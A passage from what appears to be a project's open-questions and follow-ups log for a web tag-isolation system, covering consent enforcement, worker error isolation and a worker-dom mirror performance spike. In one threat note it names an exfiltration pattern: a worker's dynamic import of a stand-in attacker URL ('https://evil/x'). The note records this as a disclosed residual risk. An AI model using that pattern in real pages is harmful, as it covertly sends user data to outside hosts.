live GitHub Actions run has NOT been executed;** the first push should confirm
the "job appears in Actions and completes" observable (spec A2).

## Spec 008 (GA4 purchase) follow-ups — surfaced by the 008 design review (2026-08-27)

### OQ14 — Chamber-side isolation of a throwing mapper — ⚠️ PULLED INTO MVP1 2026-08-27 (→ spec 009)
**Scope:** Pulled into MVP1 scope 2026-08-27 ([mvp1.md](releases/mvp1.md) Cutline)
— a core ADR-0001 chamber-isolation guarantee that is stated but not
implemented, not a purchase-specific nicety. To be closed by **spec 009**.
**Deferred:** Spec 008 makes `mapToMp` **throw** on a contract-invalid `purchase`
(the first throwing path in the mapper). But its worker caller
[`core/chamber.worker.js`](../../core/chamber.worker.js) runs the map inside
`self.onmessage` with **no try/catch**, and [`core/airlock.js`](../../core/airlock.js)
registers `worker.onmessage` with **no `worker.onerror`**. So an uncaught throw
never reaches `self.postMessage({ ready })` — the **entire cycle's batch (all
events × all trackers) is lost silently**, which is *worse* than the
unattributed conversion 008 prevents, and contradicts `architecture.md` Q1's
chamber-isolation contract ("drop/restart just the failing chamber; other
chambers and the page unaffected"). Throwing from the pure mapper is only
defensible if the caller catches **per event**.
**Resolution trigger:** Before wiring real `purchase` traffic. Fix belongs in
the caller/airlock (per-event try/catch + `worker.onerror`), out of 008's
`map.js`-only surface. Related to OQ9 (MVP2 chamber isolation).

### ~~OQ15 — `ga4_mp_conformance` does not cover `purchase` (schema can't represent `items[]`)~~ — RESOLVED 2026-08-27 (spec 010-01)
**Resolved by spec 010-01:** `ga4-mp-request.schema.json` now models `items[]`
(a `$defs/item` array, ≥1 of `item_id`/`item_name`), a `ga4-mp-purchase.golden`
fixture is in the validator's `mustPass`, and 5 item-shape negative controls are
in `mustFail` — so `score_ga4_mp_conformance` covers the purchase conversion like
every other event. Contract doc: `contracts/ga4-mp.md` "Ecommerce `items[]`".
**Scope:** Pulled into MVP1 scope 2026-08-27 ([mvp1.md](releases/mvp1.md) Cutline)
— extends the hermetic conformance oracle to the key conversion event. Closed by
**spec 010**.
**Deferred:** The pinned
[`contracts/ga4-mp-request.schema.json`](../../contracts/ga4-mp-request.schema.json)
restricts `params` values to `anyOf[string, number, boolean]`, so an ecommerce
`items[]` **array-of-objects is rejected by the contract**, and there is **no
`ga4-mp-purchase.golden.json` fixture**. So the hermetic conformance oracle never
validated the key conversion event, and a *valid* purchase body produced by
`mapToMp` would fail its own pinned schema. Spec 008's premise ("the generic
mapping already conforms") was corrected in its Non-goals.
**Resolution trigger:** When the purchase route needs servo-unattended
conformance coverage — add an ecommerce `items` shape to the schema + a purchase
golden fixture (then `ga4_mp_conformance` gates purchase like the other events).
Interacts with OQ3 (vendor-neutral schema now vs emergent).

### OQ16 — Isolation of a throwing mapper on the unload/critical (main-thread) egress path
**Deferred:** Spec 009-01 isolates a throwing `mapToMp` on the **worker** cycle
path (`core/chamber.worker.js` `mapBatch`). But the OQ10 unload fast path maps
+ dispatches **synchronously on the main thread** — `core/airlock.js`
`unloadFlush` → `createCriticalDispatcher` (`core/egress.js`) — and does **not**
route through `mapBatch`, so a throwing descriptor (e.g. a malformed `purchase`)
in the `visibilitychange`→`hidden` window has **undefined isolation** on the
critical path: the throw would propagate in the unload handler, potentially
losing the whole last-beacon flush. Surfaced by the 009-01 arch review.
**Resolution trigger:** Before real `purchase` traffic uses the unload/critical
path — mirror `mapBatch`'s per-descriptor try/catch (or route the critical map
through the same guarded helper) in `core/egress.js`'s critical dispatcher.
Related to OQ14 (this is the same containment guarantee at a second seam) and
OQ10 (the egress model).

## Spec 017-01 (data-use consent reshape + the consent machinery) follow-ups

**Delivered (2026-08-30):** `core/consent.js` (vendor-neutral ADR-0007 taxonomy +
`resolveConsent`) and `connectors/ga4/consent.js` (`shapeMpConsent`, the GA4
data-use → MP `consent`-object shaping) are folded into `ctx` PRE-`createAirlock`
in `adapters/eds/index.js`, so a denied `ad_user_data`/`ad_personalization`
reaches the MP `consent` body field at BOTH mapping sites (the worker's
`mapToMp` and the sync fast path's `core/egress.js`) — see
[slice-01](specs/017-mvp3-purpose-vector-consent/slice-01-data-use-reshape.md).
Named follow-ups from this slice, not attempted here:

- **Mid-session consent update.** The 017-01 seam is boot-time/pre-construction
  only (AC6): the worker's `ctx` is a frozen structured-clone snapshot taken at
  `init`, so a consent change arriving mid-session cannot reach it via the
  current `ctx` fold alone. Honoring it needs (a) a NEW worker message type —
  `core/airlock.js` currently only speaks `init`/`events` — carrying a `ctx`
  (or consent-delta) re-send, and (b) per-purpose replay/stop semantics (ADR-0007
  Open questions: on grant, replay *pending*-held events per Q2's
  flush-on-arrival; on revoke, stop future egress for that purpose —
  already-sent cannot be unsent). A post-construction `setConsent(...)` handle
  method alone is NOT sufficient — it would reach only the sync path's live
  `ctx` reference, never the already-cloned worker `ctx` (017-01 frame-critique).
  **Partially resolved by [017-03](specs/017-mvp3-purpose-vector-consent/slice-03-seal-hold-drop.md),
  2026-08-30** — see that slice's own follow-ups section below: the SEAL side
  (hold-pending -> flush-on-arrival) now has its own main-thread `setConsent`;
  the worker `ctx` re-send this bullet describes is specifically for the
  mapper's *reshape* ① and remains open.
  **Further resolved for the seal path by [045-01](specs/045-consent-hold-until-granted/slice-01-seal-hold-mode.md),
  2026-09-12** — a `holdOnDenied` held beacon is RE-MAPPED on grant (rebuilt under
  the now-current consent/ctx via the connector's `remap` — fresh consent-gated ctx
  like `_gcl_au`→`auid`, granted `gcs`/`npa`), resolving the *grant-flush* direction
  for opted-in connectors so the flush no longer re-sends the stale under-denial
  payload. Two known limits remain: (a) the re-map path is **wired-but-inactive**
  until a consumer supplies `remap` AND attaches its source `event` on ready beacons
  (the additive optional `EgressRequest.event` channel) — g-ads wires it end-to-end
  in [044-02](specs/044-google-ads-connector/slice-02-denied-seal-hold.md); and
  (b) ~~`remap` rebuilds **one** request per held item, so a connector that fans one
  event out to N held beacons is not yet supported~~ — **RESOLVED 2026-09-13 by
  [045-03](specs/045-consent-hold-until-granted/slice-03-fanout-remap.md) /
  [ADR-0024](decisions/adr-0024-fanout-remap-per-beacon-key.md)**: a fan-out connector
  tags each beacon with an additive-optional `EgressRequest.remapKey`, threaded into
  `remap(event, consent, remapKey)`, so each held beacon re-maps to its own form (1:1
  connectors byte-identical). Coordinated fan-outs (beacons sharing a non-derivable
  value) remain out of scope (ADR-0024 Open questions). The
  *revoke* direction (stop future egress) and the worker `ctx` re-send for the
  mapper reshape ① remain open.
- **Consent-Mode `gtag` / TCF `__tcfapi` seam drivers.** ADR-0007 names these as
  drivers onto the SAME pre-construction consent-input seam `adapters/eds/index.js`
  now folds through (a host-provided vector today); a `gtag('consent', …)`
  listener or a `__tcfapi` bridge would source that same vector, not replace the
  seam. Neither driver is built.
- **Alloy / wrapped-SDK consent.** 017-01 shapes only the GA4 Measurement-Protocol
  `consent` body field; Alloy's XDM body has its own vendor consent shape
  (Adobe Experience Platform's `consent` array on the XDM event / `setConsent`
  API), unaddressed by this slice's GA4-specific shaper. A wrapped-SDK consent
  reshape is a separate follow-up, parallel to `connectors/ga4/consent.js` but
  reading Alloy's own vendor shape.
- **Google Consent Mode semantic detail.** ADR-0007's Assumptions flag that the
  *transport split* (MP `consent` object vs gtag's gcs/gcd) is repo-grounded,
  but the exact current semantics of `ad_user_data`/`ad_personalization` under
  Google's Consent Mode v2 docs were not re-verified against Google's live
  documentation as part of this slice — a wrong or aged semantic detail there is
  a driver revision, not a structural bet, but should be checked before this
  reshape is relied on for real compliance posture.

## Spec 017-03 (seal hold-pending + strict-drop) follow-ups — spec 017 COMPLETE

**Delivered (2026-08-30):** the THIRD ADR-0007 enforcement point — the seal
(point ③) — now holds a beacon whose governing purpose (the connector's
declared `purposes.egress`, e.g. GA4 -> `analytics_storage`) resolves
**pending**, at the async `worker.onmessage` dispatch seam in
`core/airlock.js` (`core/consent.js`'s new vendor-neutral `egressVerdict`),
composed BEFORE 016-01's endpoint ceiling. This slice builds its OWN
main-thread consent-update path — a mutable `consentVector` + the returned
handle's `setConsent(vector)` — DISTINCT from 017-01's still-deferred worker
`ctx` re-send: held beacons are already-mapped `{ url, body }`, so a flush on
a pending→granted edge is a pure main-thread re-`fetch`, no worker round-trip
and no re-map. A declared **strict** regime (a boot property on the `consent`
input — ADR-0007 leaves *where* the regime is declared an open question; this
slice picked the simplest available option, not a pinned seam contract) drops
an un-granted beacon outright instead of holding it. The sync/unload fast
path (`pushCritical` + the `unloadFlush` ring tail) can only DROP, never hold
— there is no "later" at teardown to flush to. `adapters/eds/index.js` wires
GA4's `["analytics_storage"]` purpose into `egressPurposes`, gated on
`opts.consent` being provided at all (mirroring 017-01/017-02's own
`consent ? … : …` back-compat idiom) — see
[slice-03](specs/017-mvp3-purpose-vector-consent/slice-03-seal-hold-drop.md).
**ADR-0007's three-point consent model is now fully enforced for GA4** (mapper
reshape ①, cookie-capability deny ②, seal hold/strict-drop ③) — see
[docs/releases/mvp3.md](releases/mvp3.md). Named follow-ups, not attempted here:

- **The worker `ctx` re-send for the mapper *reshape* ①.** A flushed beacon
  carries whatever `consent`-reshape (017-01) was folded into `ctx` at BOOT
  time, never a mid-session reshape update — this slice gates *dispatch*
  (send/hold/drop), not the *payload*. Still needs the new worker message
  type + re-send the 017-01 "Mid-session consent update" bullet above
  describes. **Cross-reference (spec 042):** the GET-shaped unload/critical
  `requestMapper` (ga4-gtag/pixel, `core/airlock.js`) is itself a closure over
  a main-thread `ctx`/config snapshot taken once at `createAirlock`-time — a
  future 017-01 ctx-resend into the worker's copy would need a matching
  main-thread refresh here too, or the unload beacon would silently diverge
  from the worker's cycle path (see the spec-042 resolution note under
  "Spec 041-01 … follow-up" above).
- **Per-purpose replay/STOP on revoke.** 017-03 only handles the
  pending→granted direction (flush). A granted→denied/pending edge mid-session
  does not retroactively un-send already-dispatched beacons (ADR-0007: "already-
  sent cannot be unsent") — and does not currently stop a THEN-pending purpose's
  future beacons from newly holding either (that falls out of `egressVerdict`
  being re-evaluated per-dispatch, but no explicit revoke-driven test/behavior
  was authored here).
- **Prerender-aware per-purpose holding.** AD-9's existing prerender-aware
  held-until-activation model is binary; making IT per-purpose (as opposed to
  just the pending-consent hold this slice delivers) is not addressed.
- **Strict-regime declaration site.** This slice declares strict via a `consent`
  input **boot property** (`consentStrict`) — the simplest available option
  among ADR-0007's still-open "where is the regime declared" question, not a
  pinned seam-contract answer. A CMP driver or per-connector manifest property
  are both still open alternatives if a real deployment needs finer control.
- **Alloy / wrapped-SDK seal enforcement.** Like 017-01's mapper reshape, the
  seal's `egressPurposes` gate is wired for GA4 only (`adapters/eds/index.js`);
  alloy's `purposes` manifest annotation (012-04) remains declared-not-enforced
  — no `egressPurposes` gate is wired at alloy's wrapped-SDK dispatch seam
  (`core/wrapped-sdk-host.js`). Consent enforcement for alloy is out of scope
  for spec 017 (GA4-only, per the spec's own framing).

## Spec 020 (alloy XDM governance) follow-ups — spec 020 COMPLETE (alloy governed)

**Resolved (spec 020, 2026-08-31):** the 017-03 alloy-consent residual above is
**RESOLVED** — alloy egress is now consent-enforced at `core/wrapped-sdk-host.js`'s
`dispatchInterceptedFetch` via `egressVerdict(consent, egressPurposes, {strict:true})`
(the TRUSTED seam-side drop) + the in-chamber `setConsent` command
(`connectors/alloy/consent.js` → the Adobe 2.0 shape, driven `configure → setConsent →
sendEvent`). The probe (020-01) found alloy's payload read-minimized by
construction (`toXdm` 2-field allowlist + `context:[]`), with an optional Edge-safe
defense-in-depth strip. **Superseded in part by [ADR-0062](decisions/adr-0062-stock-default-parity.md) (2026-11-13):** that minimization is no longer the default (`context` defaults to stock and `toXdm` forwards the site `xdm`); the strip stays optional. Follow-up slices: [067-08](specs/067-shared-seal-defaults/slice-08-alloy-context-option.md) (configurable `context`) and [067-10](specs/067-shared-seal-defaults/slice-10-seam-input-governance.md) (input governance at the seam). Recorded in [ADR-0013](decisions/adr-0013-alloy-consent-enforcement.md)
(supersedes ADR-0012's alloy-Split + resolves ADR-0007's alloy residual). **Named follow-ons:**
- ~~**`pending → hold+flush` for the alloy seam**~~ — **RESOLVED 2026-11-20** by [ADR-0062](decisions/adr-0062-stock-default-parity.md) point 4 ("hold and flush on grant") plus [068-01](specs/068-seam-consent-follow-up/slice-01-flush-on-grant.md): the seam parks a pending request and sends it once on grant (Alloy only: `flushOnGrant` opt-in; the Google seam is unchanged, see 068-01 design call). History: 020-02 did `pending → drop` (fail-closed, the
  first-impl choice: the alloy interact is a synchronous vendor round-trip, not a queued `{url,body}`
  beacon like GA4's 017-03 async seal, so a hold+flush needs a replay decouple that does not yet exist
  for the wrapped-SDK path). **Open question (020-02 arch review):** is pending-window data loss
  acceptable for alloy, or should hold+flush be prioritized? Resolution trigger: a deployment where
  the pending-consent window materially drops alloy analytics/personalization.
  **Update (064-19, 2026-11-20) — RESOLVED 2026-11-20 by 068-01.** The seam drop was a backstop for a stale Alloy consent cookie ("in") with page consent pending; it dropped the held request on grant. ADR-0062 point 4 settled it ("hold and flush on grant") and 068-01 built the flush: the request is sent exactly once on grant, dropped on denial or teardown (`test/adobe-b3-commands.test.js`, `067-03 residual`).
- **The live `setConsent(collect:n)` flow + HTML-rig consent wiring** — 020 characterized the setConsent
  mechanism from the alloy@2.35.0 source; a live `configure → setConsent(collect:n) → sendEvent`
  (asserting the interact is suppressed) + wiring `rig/alloy-core-host-harness.html` /
  `alloy-coalescing-core-harness.html` to pass `consent`/`egressPurposes`/`payloadDenylist` for a
  live/browser exercise is a named creds-gated follow-on (013 infra).
- ~~**Purpose-list mirror drift**~~ — **RESOLVED 2026-09-14 (structural SOT refactor).** alloy's manifest
  `purposes.egress` and the adapter's injected `egressPurposes` are now the SAME frozen exported const
  `ALLOY_EGRESS_PURPOSES` (`connectors/alloy/connector.js`), guarded by a reference-identity test
  (`test/connector-manifest-vocab-sot.test.js`) — so a manifest change can no longer silently diverge them.
  The third cited place, `connectors/alloy/consent.js`'s `COLLECT_PURPOSES`, **no longer exists** in the
  source (stale reference — the grep is empty), so alloy's egress purposes now live in exactly one home.
  (The value is unchanged: `["analytics_storage", "personalization"]`.) Original note (pre-fix): the purposes
  were a documented-but-unenforced mirror across places, the same accepted idiom as GA4's `DATA_USE_PURPOSES`.
- **The disclosed dynamic-`import()` residual** (016, worker CSP) bounds the "held at the seam" trust
  claim for ALL seam controls (ceiling / config-integrity / consent), not just consent — a `type:"module"`
  worker's `await import("https://evil/x")` exfiltrates via the specifier fetch, which no JS shim withholds;
  gated by a worker `connect-src` CSP (host-controlled response headers), not by these seam controls.

## Performance thesis (R-008) — post-MVP4

The DOM-cost-containment investigation ([R-008](research/R-008-costly-dom-martech-containment.md)) — how
airlock contains costly-DOM martech (the INP/CWV thesis). Named deferred items:

### ~~Decision: worker-dom compatibility layer (POC-B)~~ — RESOLVED 2026-09-02 ([ADR-0014](decisions/adr-0014-worker-dom-compat-minimal-mirror.md))
**Deferred:** the short-term compatibility/migration layer (Lever 2) — run an **unmodified** third-party tag
in a chamber against a virtual DOM (à la `@ampproject/worker-dom`), its computation off-thread, mutations
budgeted onto the main thread. The thing that unlocks the martech long tail whose vendors won't rewrite. NOT
the end-state (govern+schedule connectors are), and with **documented limits** (tags needing live layout
reads / sync storage / their own `window` won't work). ~~**Resolution trigger:** after POC-A lands its INP
scoreboard — then a worker-dom feasibility spike.~~ **Spike DONE ([spec 024](specs/024-worker-dom-compat-spike/spec.md),
2026-09-01):** worker-dom's async-mutation model is **AD-4-compatible** (postMessage, no SAB — the reason it,
not Partytown, is the base); **works** unmodified for write/compute-heavy tags, **won't work** for
sync-layout-read tags (layout-thrash included — a Lever-1 job). **Now-pending decision (an ADR):** adopt the
async model as the Lever-2 compat layer — **wrap `@ampproject/worker-dom` (pre-1.0/semi-maintained) vs build a
minimal airlock mirror** (leaning minimal) — then a downstream build-spec (its first AC: the confirming INP
integration probe). Detail + the works/won't-work map: R-008 + the spike's Findings.

**Mechanism VALIDATED — spike [025-01](specs/025-worker-dom-mirror/slice-01-ga4-drop-in-gate.md) DONE (2026-09-02).**
ADR-0014 chose the minimal airlock-owned mirror; 025-01 ran the confirming probe against
`@ampproject/worker-dom@0.36` and returned a **MECHANISM GO** — neither ADR-0014 kill criterion fired:
**(a)** the main-thread mutation-apply is **INP-safe** (apply p75=**8ms** vs naive 200ms, band [8,8], all 6000
mutations applied; orchestrator-re-run, not just trusted) — the ADR's central unproven bet, now grounded;
**(b)** a **real target-shape tag** (Prism 1.30) runs off-thread INP-safe — not a population-mirage (but the
population **SIZE stays open** — one worked example, not a census). **New scope input for 025-02:** the mirror
needs **ambient-global proxying beyond DOM APIs** — `screen`/`sendBeacon` are absent in the Worker global
(model-inherent → a mediated proxy the mirror must add) and `document.cookie` is unimplemented (lib-fixable).
This is anticipated by ADR-0014's open question "the exact minimal DOM-API subset — the build-spec defines it";
025-02's subset must include these ambient globals, not just DOM. **GA4 adoption axis (separate verdict, per the
ratified "drop-in is the bonus"):** unmodified gtag.js boots + runs but can't beacon for exactly those
ambient-global reasons — an **adoption/feature** signal, **not** a mechanism KILL (GA4 stays supported via the
wire-protocol connector; the drop-in is the bonus migration path). **Two benign worker-side open threads** (a
20000-element apply stall; a Prism throughput ceiling) folded in as 025-02 worker-backpressure investigation
items — not INP. **PENDING (maintainer's strategic call):** 025-02 (build the minimal mirror now, mechanism-GO'd)
**vs** prioritising [026](specs/026-generic-pixel-connector/spec.md) (the proven common-tag pixel-connector
leverage) first. ADR-0014 stands **validated, not amended** (immutable). Detail: 025-01 Findings/Outcome.

**Mirror BUILT — slice [025-02](specs/025-worker-dom-mirror/slice-02-mirror-core.md) DONE (2026-09-02).** airlock's
**own** minimal bidirectional worker-dom mirror ships (Option C realized) — a worker-side DOM mirror + a
main→worker event-forward + worker→main mutation-flush channel + a frame-budgeted main-thread apply coordinator
(reusing `core/scheduler.js`) + a mutation-apply **safety allowlist** over the real-DOM write surface.
**ADR-0014's central apply-INP bet — flagged UNMEASURED at authoring — is now MEASURED on airlock's own code:**
AC5a click-p75 = **8ms** (band [8,8], `workCompleted` full) reproducing 025-01's `@ampproject/worker-dom` band on
airlock's OWN mirror (orchestrator-re-run), and AC5b a **falsifiable** heavy-apply budget-boundedness proof
(frame-budgeted vs a naive 2000ms one-blast). `@ampproject/worker-dom` is now **devDep-only** (enumerably not
imported by any runtime module). A 3-round frame-critique caught two deep issues pre-code (the missing
main→worker event channel; an apply-INP measurement confound); both review passes then caught + fixed a
real-DOM-throw batch-crash. **Deferred → 025-03+:** a REAL tag (Prism / `innerHTML`) + a full value-level style
sanitizer covering **layout abuse** (fixed/absolute overlay clickjacking), not just URL schemes; `id`-based
DOM-clobbering hardening; ambient-global proxies (`screen`/`sendBeacon`/`cookie`) → 025-04; the Lever-3
budget/circuit-breaker; and the DOM-chamber's `build.mjs` bundle entry (the same live-rollout gap the pixel
worker has). ADR-0014 remains **validated, not amended**.

**Real tag through the mirror — slice [025-03](specs/025-worker-dom-mirror/slice-03-real-tag-innerhtml.md) DONE
(2026-09-02): the central apply-INP bet, measured on a REAL `innerHTML`-heavy tag, is a NET INP REGRESSION.**
025-02 proved the mechanism on a **synthetic** chunkable-write tag (8ms). 025-03 ran a **real** one — Prism syntax
highlighting via `element.innerHTML` — governed-through-the-mirror **vs** the naive main-thread `innerHTML`
baseline, apply-window p75 (023's within-storm method, NOT the async-decoupled click-p75 false-green 025-02
flagged). Result, orchestrator-re-run, both review passes confirming the rig is FAIR: **governed apply-window
p75 = 24.1ms vs naive 11.5ms (~2×) — a net regression**. The sanitize round-trip (main-thread `DOMParser` parse +
whole-tree walk + reserialize over the **148KB output**) exceeds the off-thread tokenization savings (the **12KB
input**), so moving Prism behind the airlock makes the apply *slower* on the main thread than just letting Prism
write. **This is the honest Tier-0-viability boundary** ADR-0014 itself warned about ("Tier 0 covers a MINORITY of
costly tags"): airlock's mirror contains INP for the **chunkable-write** subset (many structured DOM ops that the
frame-budgeted coordinator can spread across frames) but is a main-thread **LOSS** for **`innerHTML`-heavy** tags —
which are most real DOM-heavy tags. ADR-0014 is **recorded-against, not amended** (immutable): the central bet is
now measured on real work with an **adverse** result on this tag class. **Strategic implication for the thread:** the
mirror's realized value is **narrow** — it helps chunkable structured-write tags, not blob-`innerHTML` tags. Options
for the innerHTML class (none built): a **cheaper sanitize** (streaming/tokenizing sanitizer that avoids the full
parse+reserialize round-trip), **chunked DOM-building** (turn one `innerHTML` blob into many budget-schedulable
structured ops so it re-enters the subset the mirror *does* help), or simply **leaving innerHTML-heavy tags on the
main thread** and reserving the mirror for the tags it measurably helps. **Deferred → 025-04+:** ambient-global
proxies (`screen`/`sendBeacon`/`cookie`); the Lever-3 budget/circuit-breaker; Tier-1 SAB (could serve sync-read
tags but re-incurs the AD-4 embed breakage ADR-0014 ruled out for Tier 0). A full value-level style sanitizer
(layout-abuse / clickjacking, not just URL schemes) also remains — 025-03 shipped the URL/`on*`/tag-strip denylist
(`core/sanitize-html.js`), an honest denylist boundary (mutation-XSS out of scope), not the value-level allowlist.

**DECISION 2026-09-03 — Lever 2 triage posture; 025-04 + Tier-1 SAB PAUSED** (see
[lightweight-decisions.md](decisions/lightweight-decisions.md#2026-09-03--worker-dom-mirror-lever-2-triage-posture-pause-deeper-infra)).
The maintainer, reading the 025-03 net-regression above, chose to **triage and move on**: the mirror stays shipped for
the **chunkable-write** subset it measurably helps, `innerHTML`-heavy tags stay on the main thread, and the deeper
worker-dom infra here — **025-04 ambient-global proxies** and **Tier-1 SAB** — is **PAUSED** (not killed) in favor of
the proven **026 pixel-connector** leverage. The two `innerHTML`-class escape hatches (cheaper streaming sanitizer;
chunked DOM-building) remain the named revisit conditions, alongside a real-stack breadth survey sizing the
chunkable-write subset. Lever-3 (below) is a **separate**, cross-cutting deferral, unaffected by this call.

### Decision: Lever 3 circuit-breaker (budget enforcement) — DEFERRED
**Deferred:** POC-A builds Lever 3's **measurement** half (the before/after INP scoreboard). The
**enforcement** half — a per-tag INP/TBT budget that throttles/trips a runaway tag, + the inspector surfacing
"tag X cost you N ms" — is deferred. **Resolution trigger:** once the measurement rig exists (POC-A) and a
tag is shown to blow a budget; also needs the "what does trip do (defer/throttle/kill), and does killing
mid-mutation leave the DOM half-written?" question answered. Detail: R-008 Open questions.

## Spec 032 (config-driven instrumentation) follow-ups — surfaced by the 032-01 reviews (2026-09-04)

> Deferred during 032-01 (`boot(config)` + the composite handle). The config surface is deliberately **experimental /
> not-yet-frozen**; a later config-surface freeze (a follow-on ADR extending ADR-0017) is where any of these that
> survive get frozen. None blocked 032-01. _(2026-09-07, ADR-0018: "the 1.0 API pin" here was the stable-core pin; "1.0"
> itself is now the adoption bar.)_

### Decision: Declarative event capture / per-event routing — DEFERRED
**Deferred:** 032 ships the config that **selects + parameterizes** connectors + declares governance; **event
capture stays built-in** (GA4's EDS wiring) or the site's explicit `push()`. Config-expressed capture rules
(selectors→events) and **per-event routing** (which event goes to which connector) are out of scope. A specific
sub-question the 032-01 arch pass raised: GA4 is a declared **`["*"]` catch-all** while pixels are default-deny, so
`composite.push({event:"lead"})` in a `[ga4, pixel]` config **also** emits a GA4 `lead` — should a multi-connector
`ga4` entry gain an optional `eventMap`-style gate so "each tag reacts" is symmetric? (The composite fan-out is
already gated by each connector's declared `manifest.events`, so nothing leaks to a connector that doesn't declare
the event; this is about GA4's *intended* catch-all, not a leak.)
**Resolution trigger:** a real adopter needs event-name→connector routing the built-in capture + `push()` don't
cover; or that later config-surface freeze.

### ~~Decision: `*_MANIFEST_EVENTS` single source of truth — DEFERRED (craft nit)~~ — RESOLVED 2026-09-14

**RESOLVED 2026-09-14 (structural SOT refactor).** Each connector now EXPORTS its declared vocabulary from its own
module — `GA4_EVENTS`/`GA4_EGRESS_PURPOSES` (`connectors/ga4/connector.js`), `GA4_GTAG_EVENTS`/`GA4_GTAG_EGRESS_PURPOSES`
(`ga4/gtag.js`), `HELIX_RUM_EVENTS` (`helix-rum/connector.js`), `GOOGLE_ADS_EVENTS`/`GOOGLE_ADS_EGRESS_PURPOSES`,
`FLOODLIGHT_EVENTS`/`FLOODLIGHT_EGRESS_PURPOSES`, `ALLOY_EVENTS`/`ALLOY_EGRESS_PURPOSES` — as a FROZEN const the
connector's OWN `manifest.events`/`manifest.purposes.egress` references AND `adapters/eds/index.js` imports. The adapter's
prior hand-maintained `*_MANIFEST_EVENTS`/`*_EGRESS_PURPOSES` mirror consts are DELETED; the manifest and the adapter now
share the SAME reference, so drift is structurally impossible (no "keep in sync" comment). Locked by a reference-identity
guard: `test/connector-manifest-vocab-sot.test.js` asserts `manifest.events === X_EVENTS` (and egress) per connector, so a
future re-inlined literal fails loudly (mutation-verified). Full suite + `node build.mjs` green (the adapter now
transitively imports `ga4/connector.js` → tree-shaken to the vocab consts). **Original deferral note (pre-fix):** the
adapter's fan-out gate used hand-maintained mirrors of the connectors' own `manifest.events`, kept correct by a comment;
the pixel path already avoided this by deriving from the vendor factory.
**Resolution trigger:** helix-rum's checkpoint set widens again (spec 022-05), or a third connector needs a
non-`["*"]` vocabulary. _(No longer applicable — the vocabularies are now imported from the one home; widening a checkpoint
set is a single edit there.)_

### ~~Decision: Composite read-namespacing + `sampled` surfacing — DEFERRED (minor)~~ — RULED 2026-09-05 (spec 037-01)
~~**Deferred:** the composite `getState`/`stats` read `handles[0]` (declaration-order-coupled; documented), and the
composite does not surface helix-rum's `sampled` flag. Terminal pre-1.0 choices; a per-connector read namespace
(e.g. `getState({connector})`) would resolve both.~~
**Resolution trigger:** a caller needs a specific connector's projection from a multi-connector composite; or the 1.0 pin.
**Ruled by [ADR-0017](decisions/adr-0017-airlock-1-0-api-contract.md) (spec 037-01):** the 1.0 pin does NOT fix this
with a per-connector read namespace — composite read-namespacing and `sampled` surfacing are explicitly **NOT
FROZEN at 1.0**, riding the same experimental carve-out as the standalone per-connector boot handles (which vary
by design). A per-connector read namespace (e.g. `getState({connector})`) remains a candidate future addition if
a caller needs it, but is not committed by this ADR.

### Decision: alloy config-wiring (`{type:"alloy"}` in `boot(config)`) — ANALYTICS (033-02) + PERSONALIZATION (033-03) LANDED — config-surface gap CLOSED
**Analytics config-surface gap CLOSED (2026-09-04, spec 033-02):** `{type:"alloy", bundleUrl, …}` now boots Adobe/alloy
through the config surface via `bootAlloy` (`adapters/eds/index.js`) over `core/wrapped-sdk-host.js` (extended for N
sequential events) + airlock's classic alloy chamber worker (CSP-load fixed: a worker-realm Trusted Types policy +
`importScripts(policy.createScriptURL(bundleUrl))`, emitted as a 5th `format:"iife"` `dist` entry). The stock
`@adobe/alloy` bundle is **adopter-supplied** via `bundleUrl` ([ADR-0016](decisions/adr-0016-alloy-stock-bundle-site-supplied.md));
airlock does not ship it. Schema `{type:"alloy"}` branch + golden/negative fixtures + README landed. So MVP6's named
"GA4 + Adobe/alloy" config-surface gap is **CLOSED for the analytics case**. `bootAlloy` wires the TRUSTED seam gates:
config-integrity (spec 015 — pins the `configId` tenant to the host-owned datastream; a re-tenant to an attacker org
is HELD, load-bearing because ADR-0016 permits an untrusted cross-origin bundle), the endpoint-ceiling (spec 016 — the
grounded interact FLOOR), and the strict consent drop (020-02).

**Personalization config-surface gap CLOSED (2026-09-04, spec 033-03):** the alloy chamber's `{type:"decisions"}`
message — previously un-consumed by `createWrappedSdkHost` — is now delivered through `caps.decisions.deliver` to the
composite handle and applied host-side via `reserveSpace` (the worker touches NO DOM; propositions cross as DATA,
012-03/018). The no-flicker design is a TWO-PHASE eager/lazy split (frame-critique): a NEW lightweight eager entrypoint
`reservePersonalization(config)` (`adapters/eds/reserve-personalization.js`, its OWN `build.mjs` dist entry — build
asserts it carries no `createAirlock`) reserves the configured `__view__` box BEFORE paint in `loadEager`; the handle is
handed off to `boot(config, { reservedPlacements })`, and `bootAlloy` awaits + fills it lazily — NEVER lazily reserving
as a fallback (a post-paint reserve reintroduces the flicker). The `proposition_display` exposure routes through the
composite to an analytics `["*"]` sink (GA4); alloy's `["page_view"]` handle ignores it (no loop). Schema `placements`
(single `__view__`) + golden/negative fixtures landed; proven end-to-end in `rig/alloy-decisions.mjs` (reserve < appear,
geometry unchanged, exposure captured by GA4 / ignored by alloy) + `test/eds-boot-alloy.test.js`. **So MVP6's named
"GA4 + Adobe/alloy" config-surface gap is now CLOSED for BOTH analytics and personalization.**

**Documented limitations parked as named follow-ons (033-03):**
- **analytics-yes / personalization-no coarse consent — RESOLVED end-to-end (2026-09-05, spec [034-01](specs/034-alloy-config-followups/slice-01-coarse-consent-split.md)).** The all-or-nothing hold is GONE, via TWO
  reconciled halves: **(A) the chamber-delegate LIVENESS fix** — `connectors/alloy/consent.js`'s `shapeAlloyConsent` now
  sets alloy's single `collect` switch to `"y"` iff **`analytics_storage`** resolves granted (was: iff BOTH governing
  purposes granted). This is required because alloy's one general consent purpose (`consentPurpose.js` GENERAL) cannot
  express analytics-yes/pzn-no, and `collect:"n"` makes alloy's `awaitConsent()` REJECT the send BEFORE the request is
  built (`createEventManager.js:70` gates `sendEdgeNetworkRequest` at `:99`) — so the old both-required gate suppressed
  analytics upstream of the seam on any pzn denial. Now alloy SENDS whenever analytics is consented. **(B) the TRUSTED
  seam ENFORCEMENT** — `core/wrapped-sdk-host.js`'s intercepted-fetch path, when `personalization` is un-granted but
  `analytics_storage` is granted, STRIPS the per-event `events[].query.personalization` (driven by the LIVE `consentRef`)
  and gates the analytics-only interact on `["analytics_storage"]`. Defense-in-depth: delegate = liveness, seam = trusted
  per-event enforcement. analytics-denied → `collect:"n"` suppresses the interact upstream (and the seam would hold it
  too if a misbehaving chamber fired anyway); both-granted unchanged (full interact + decisions). Grounded creds-free
  against the installed `@adobe/alloy@2.35.0`: the seam-stripped body deep-equals alloy's own
